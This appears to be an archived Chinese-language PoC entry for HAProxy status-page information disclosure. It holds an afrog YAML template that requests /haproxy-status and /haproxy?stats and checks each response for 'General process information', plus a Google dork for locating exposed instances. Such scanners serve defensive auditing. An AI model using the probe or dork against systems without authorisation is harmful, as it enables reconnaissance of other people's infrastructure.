---
title: 'haproxy-status-info-leak: HAProxy status 负载均衡状态'
cve: ''
severity: 中危
type: ''
vendor: ''
product: HAProxy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/haproxy-status-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/eHqAwwmKzNz5UHiMF9teKncc5Bz2KORrOgOdjmKVO7jlVJeV4W8v2TkxQgrq6TRjHPV6yDVkGeS2eSUOBNfcDLNht2mJ_aONe_UCpo1i
references:
- https://www.haproxy.com/documentation/haproxy-configuration-tutorials/alerts-and-monitoring/statistics/
- https://github.com/haproxy/haproxy/issues/2727
- https://discourse.haproxy.org/t/how-do-i-see-the-state-of-haproxy/175
- https://www.cnblogs.com/niewd/p/16075600.html
- https://developer.aliyun.com/article/477653
- https://hackerone.com/reports/1884372
- https://www.cnblogs.com/you-men/p/12979599.html
- https://zhuanlan.zhihu.com/p/394575524
- https://blog.csdn.net/weixin_63970667/article/details/141097817
- https://www.ink8s.com/2024/01/21/haproxy-%E8%B4%9F%E8%BD%BD%E5%9D%87%E8%A1%A1/
---

# haproxy-status-info-leak: HAProxy status 负载均衡状态

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eHqAwwmKzNz5UHiMF9teKncc5Bz2KORrOgOdjmKVO7jlVJeV4W8v2TkxQgrq6TRjHPV6yDVkGeS2eSUOBNfcDLNht2mJ_aONe_UCpo1i) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：HAProxy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

前端负载均衡，监控后端状态，高可用。Dork to find system info leaks using haproxy stats.Google Search: inurl:haproxy-status site:example.com

## PoC

```yaml
id: haproxy-status-info-leak

info:
  name: HAProxy status 负载均衡状态
  author: 不动明王
  severity: medium
  verified: true
  description: |-
    前端负载均衡，监控后端状态，高可用。
    Dork to find system info leaks using haproxy stats.
    Google Search: inurl:haproxy-status site:example.com
  reference:
    - https://www.cnblogs.com/yinzhengjie/p/12147925.html
    - https://www.exploit-db.com/ghdb/4191
  tags: haproxy,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /haproxy-status
    expression: response.status == 200 && response.body.bcontains(b'General process information')
  r1:
    request:
      method: GET
      path: /haproxy?stats
    expression: response.status == 200 && response.body.bcontains(b'General process information')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_haproxy-status-info-leak-haproxy-status-负载均衡状态.yaml`](../../pocs/2025/2025_haproxy-status-info-leak-haproxy-status-负载均衡状态.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/haproxy-status-info-leak.yaml
- https://www.haproxy.com/documentation/haproxy-configuration-tutorials/alerts-and-monitoring/statistics/
- https://github.com/haproxy/haproxy/issues/2727
- https://discourse.haproxy.org/t/how-do-i-see-the-state-of-haproxy/175
- https://www.cnblogs.com/niewd/p/16075600.html
- https://developer.aliyun.com/article/477653
- https://hackerone.com/reports/1884372
- https://www.cnblogs.com/you-men/p/12979599.html
- https://zhuanlan.zhihu.com/p/394575524
- https://blog.csdn.net/weixin_63970667/article/details/141097817
- https://www.ink8s.com/2024/01/21/haproxy-%E8%B4%9F%E8%BD%BD%E5%9D%87%E8%A1%A1/
